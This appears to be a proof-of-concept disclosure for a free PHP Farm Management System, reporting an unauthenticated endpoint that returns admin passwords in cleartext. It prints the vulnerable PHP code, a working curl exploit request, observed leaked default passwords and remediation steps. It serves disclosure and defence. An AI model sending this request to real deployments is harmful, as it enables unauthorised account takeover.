# PoC — Farm Management System (PHP): Unauthenticated Admin Password Disclosure

**Target:** *Farm Management System in PHP/CSS/JavaScript and MySQL* (free-download project, "Farm-Management-System-IOT")
**Vulnerability class:** Broken Access Control → Cleartext Credential Disclosure → Full Account Takeover
**Affected endpoints:** `module/getAdminUnPw.php`, `module/GetShopUnPW.php`
**Authentication required:** **None** (no session, cookie, or token)
**Severity:** Critical (CVSS 3.1: `AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H` ≈ 9.8)

> Research artifact. Reproduced only against a **local copy** of the downloaded application. Do not run against systems you do not own or are not authorized to test.

---

## 1. Summary

The application exposes an endpoint that accepts a username and returns that account's
**stored password in cleartext** as JSON. There is no authentication or authorization check,
and passwords are stored unhashed, so the response *is* a working credential.

This is an architectural flaw: the AngularJS front end fetches the password to the browser and
compares it client-side, so the password **must** be exposed to the network for login to function.
Any anonymous attacker can retrieve admin and shop-employee credentials and log in.

## 2. Vulnerable code

`module/getAdminUnPw.php`:

```php
$connect = mysqli_connect("localhost", "root", "", "fmsmy");
$data = json_decode(file_get_contents("php://input"));
if(count($data) > 0) {
    $username = mysqli_real_escape_string($connect, $data->username);
    $sql = "SELECT Password FROM admin WHERE User_Name='$username'";
    $result = mysqli_query($connect,$sql);
    if (mysqli_num_rows($result) > 0) {
        while($row = mysqli_fetch_assoc($result)) { $pw = $row['Password']; }
        $output = array('value' => $pw);
        echo json_encode($output);   // <-- password handed to anyone who asks
    }
    else { echo $sql; }              // <-- also echoes raw SQL on a miss
}
```

`module/GetShopUnPW.php` is identical against the `farmshopemployee` table.

## 3. Exploit

A single unauthenticated request:

```bash
curl -X POST http://TARGET/module/getAdminUnPw.php \
     -H 'Content-Type: application/json' \
     --data '{"username":"sa"}'
```

See [`exploit.sh`](exploit.sh) for a parameterized version.

## 4. Observed results

Seeded from the project's own shipped `database file/fmsmy.sql`:

| Request body | Server response |
|---|---|
| `{"username":"sa"}` | `{"value":"12"}` |
| `{"username":"pasan"}` | `{"value":"123"}` |
| `{"username":"sam123"}` (shop variant) | `{"value":"tgthh"}` |
| `{"username":"doesnotexist"}` | `SELECT Password FROM admin WHERE User_Name='doesnotexist'` (SQL info leak) |

The `value` field is the admin's cleartext password → attacker logs into the admin console.
On a lookup miss the endpoint prints its own SQL query (secondary information disclosure).

## 5. Reproduce locally

[`reproduce_local.sh`](reproduce_local.sh) stands up a throwaway MariaDB + PHP server, seeds the
shipped admin rows, and runs the exploit. Point `APP` at your extracted copy of the application:

```bash
APP=/path/to/Farm-Management-System-IOT-master ./reproduce_local.sh
```

### Note on PHP version
The project targets ~2018 XAMPP (PHP 5.6–7.x). On PHP 8+, the file's own `count($data)` on a
JSON object throws a fatal `TypeError` (a separate bug in the app), so the endpoint 500s instead
of leaking. The reproduction harness serves a copy with a single compatibility shim —
`count($data)` → `count((array)$data)`, exactly the PHP ≤7.1 semantics — leaving the vulnerable
logic (no auth check, returns the password) byte-for-byte unchanged. On the intended runtime the
**original file** leaks as-is.

## 6. Impact

Full compromise of the admin and shop-employee consoles from an unauthenticated network position.
Chained with the project's other no-auth CRUD endpoints (`module/Admin/*`, `module/Employee/*`,
`invoice.php`, etc.), this yields total control over items, orders, invoices, and user records.

## 7. Remediation

- Delete these endpoints. Never send a password (or raw SQL) to the client.
- Authenticate **server-side only**: look up by username, `password_verify()` against a stored
  `password_hash()` value, set the session on success, return only success/failure.
- Store passwords hashed (bcrypt/argon2), not cleartext.
- Add a server-side session + role check to every administrative endpoint.
- Rotate every credential shipped in `fmsmy.sql`.
